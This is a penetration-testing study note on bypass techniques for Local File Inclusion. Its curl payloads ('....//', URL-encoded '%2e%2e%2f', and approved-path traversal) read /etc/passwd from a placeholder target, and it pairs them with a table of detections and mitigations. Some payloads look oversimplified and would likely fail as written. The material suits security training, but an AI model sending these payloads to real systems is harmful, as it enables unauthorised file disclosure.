```markdown
---
tags:
  - cpts
  - penetration-testing
  - lfi-bypasses
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# LFI Bypass Techniques

> **🎯 Objective:** Understand and apply non-recursive Local File Inclusion (LFI) bypass techniques.

---

## 📋 Overview

Local File Inclusion (LFI) vulnerabilities allow an attacker to include arbitrary files on a web server. This section covers non-recursive LFI bypass methods such as using `....//`, URL encoding, and approved paths.

**Key Concepts:**
- Local File Inclusion
- Path Traversal
- URL Encoding

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script http-php-lfi <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl -X GET "<TARGET_URL>?file=....//etc/passwd"
curl -X GET "<TARGET_URL>?file=%2e%2e%2fetc/passwd"
curl -X GET "<TARGET_URL>/languages/../../../etc/passwd"
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI via `....//` | Information Disclosure | High |
| LFI via URL encoding (%2e%2e%2f) | Information Disclosure | Medium |
| LFI via approved paths (./languages/../../../) | Information Disclosure | Low |

### Misconfiguration Checklist
- [ ] Insecure file inclusion parameters in web applications.
- [ ] Lack of input validation for file paths.
- [ ] Use of default or known vulnerable configurations.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: `....//`
```bash
curl -X GET "<TARGET_URL>?file=....//etc/passwd"
```

### Attack Vector 2: URL encoding (%2e%2e%2f)
```bash
curl -X GET "<TARGET_URL>?file=%2e%2e%2fetc/passwd"
```

### Attack Vector 3: Approved paths (./languages/../../../)
```bash
curl -X GET "<TARGET_URL>/languages/../../../etc/passwd"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
N/A

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
LFI Bypass Techniques
├── Non-recursive methods
│   ├── `....//`
│   └── URL encoding (%2e%2e%2f)
└── Approved paths (./languages/../../../)
```

> [!SUCCESS] LFI Rule of Thumb
> Always test for non-recursive path traversal and approved directory paths.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| LFI via `....//` | WAF rules to block suspicious patterns | Input validation and sanitization |
| LFI via URL encoding (%2e%2e%2f) | IDS signatures for encoded path traversal | Use of secure coding practices |
| LFI via approved paths (./languages/../../../) | File integrity monitoring | Restrict file inclusion to trusted directories |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Non-recursive methods like `....//` and URL encoding are common in LFI attacks.
> 2. Approved paths can be used as a bypass technique if not properly restricted.
> 3. Input validation is crucial to prevent LFI vulnerabilities.

---

## 🔗 Related Topics

- [[LFI Vulnerabilities]]
- [[Web Application Security]]
- [[Input Validation]]

---

## 🧪 Practice

- [ ] HTB Room: `lfi-bypass`
- [ ] CTF Challenge: `picoctf-lfi-challenge`
- [ ] Reproduce exploit manually without tools
```